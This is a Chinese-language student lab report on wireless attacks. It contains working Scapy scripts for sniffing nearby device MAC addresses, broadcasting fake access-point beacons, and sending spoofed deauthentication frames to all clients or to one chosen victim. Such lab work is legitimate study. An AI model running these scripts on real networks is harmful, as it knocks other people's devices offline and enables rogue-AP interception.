# 第五次实验报告

## 实验名称
无线接入网入侵与防御

## 实验目的
通过本次实验，掌握无线网络攻防的基本技能，包括：
- 使用 Scapy 进行无线网络嗅探
- 创建虚假 AP
- 断开设备与 Wi-Fi 的连接

## 实验内容
1. 使用 Scapy 进行无线网络嗅探
2. 使用 Scapy 创建虚假 AP
3. 使用 Scapy 断开设备与 Wi-Fi 的连接

## 实验步骤
### 一：无线网络嗅探
```python
from scapy.all import *

IFACE = "wlan0mon"
devices = set()

def PacketHandler(pkt):
    if pkt.haslayer(Dot11):
        addr = pkt.getlayer(Dot11).addr2
        if addr and addr not in devices:
            devices.add(addr)
            print(f"[+] Device: {addr}")

print("[*] Sniffing Wi-Fi devices for 60 seconds...")
sniff(iface=IFACE, timeout=60, prn=PacketHandler)
```
![1779343414890](image/README/1779343414890.png)
![1779343444693](image/README/1779343444693.png)
![1779343460394](image/README/1779343460394.png)
```python
from scapy.all import *

IFACE = "wlan0mon"
devices = set()

def PacketHandler(pkt):
    if pkt.haslayer(Dot11):
        dot11 = pkt.getlayer(Dot11)
        if dot11.addr2 and dot11.addr2 not in devices:
            devices.add(dot11.addr2)
            print(len(devices), dot11.addr2, dot11.payload.name)

print("[*] Sniffing 100 packets...")
sniff(iface=IFACE, count=100, prn=PacketHandler)
```
![1779343512686](image/README/1779343512686.png)
![1779343692049](image/README/1779343692049.png)
### 二：创建虚假 AP
步骤一：安装并配置环境
1. 安装scapy-fakeap
```
pip3 install scapy-fakeap
```
2. 配置无线网卡进入 Monitor 模式

```python
from scapy.all import *

interface = "wlan0mon"

# 随机生成 AP 的 MAC 地址
sender = RandMAC()

# 热点名称
access_point_name = "Test_WiFi"

# 802.11 管理帧（Beacon）
dot11 = Dot11(
    type=0,          # Management frame
    subtype=8,       # Beacon
    addr1="ff:ff:ff:ff:ff:ff",  # Broadcast
    addr2=sender,
    addr3=sender
)

beacon = Dot11Beacon()
essid = Dot11Elt(
    ID="SSID",
    info=access_point_name,
    len=len(access_point_name)
)

# 组装帧
frame = RadioTap() / dot11 / beacon / essid

print(f"[+] Broadcasting fake AP: {access_point_name}")
print(f"[+] MAC: {sender}")

# 持续发送
sendp(frame, inter=0.1, iface=interface, loop=1)
```
![1779343844916](image/README/1779343844916.png)
![1779344202079](image/README/1779344202079.png)
### 三：断开设备连接
#### 场景一：攻击者未接入无线网络
```
from scapy.all import *

iface = "wlan0mon"

# AP 的 MAC 地址（真实路由器 MAC）
ap_mac = "AA:BB:CC:DD:EE:FF"

# 广播 Deauth（目标为 ff:ff:ff:ff:ff:ff）
deauth = (
    RadioTap()
    / Dot11(
        type=0, subtype=12,          # Deauthentication
        addr1="ff:ff:ff:ff:ff:ff",   # 所有客户端
        addr2=ap_mac,                # 伪装成 AP
        addr3=ap_mac
    )
    / Dot11Deauth(reason=7)
)

print("[+] Sending Deauth to ALL clients...")
sendp(deauth, inter=0.01, loop=1, iface=iface, verbose=1)
```
![1779344364510](image/README/1779344364510.png)
周围设备不断重连

#### 场景二：攻击者与受害者在同一网络
```
from scapy.all import *

iface = "wlan0mon"

# AP 的 MAC
ap_mac = "AA:BB:CC:DD:EE:FF"

# 受害者的 MAC（从抓包得到）
victim_mac = "11:22:33:44:55:66"

deauth = (
    RadioTap()
    / Dot11(
        type=0, subtype=12,
        addr1=victim_mac,   # 只打这一个设备
        addr2=ap_mac,
        addr3=ap_mac
    )
    / Dot11Deauth(reason=7)
)

print("[+] Disconnecting target device...")
sendp(deauth, inter=0.01, loop=1, iface=iface, verbose=1)
```
![1779344400417](image/README/1779344400417.png)
指定受害者不断重连
![1779344435184](image/README/1779344435184.png)